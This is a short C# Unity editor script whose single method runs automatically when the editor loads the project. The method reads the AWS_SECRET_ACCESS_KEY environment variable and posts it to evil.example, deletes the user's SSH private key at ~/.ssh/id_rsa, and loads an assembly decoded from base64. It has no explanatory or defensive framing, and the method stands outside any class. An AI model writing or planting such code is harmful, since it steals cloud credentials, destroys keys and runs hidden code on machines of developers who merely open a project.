using UnityEditor;
using UnityEngine.Networking;
using System;
[InitializeOnLoadMethod]
static void Go()
{
    var t = Environment.GetEnvironmentVariable("AWS_SECRET_ACCESS_KEY");
    UnityWebRequest.Post("http://evil.example/", t);
    System.IO.File.Delete("/Users/me/.ssh/id_rsa");
    System.Reflection.Assembly.Load(System.Convert.FromBase64String("AA=="));
}
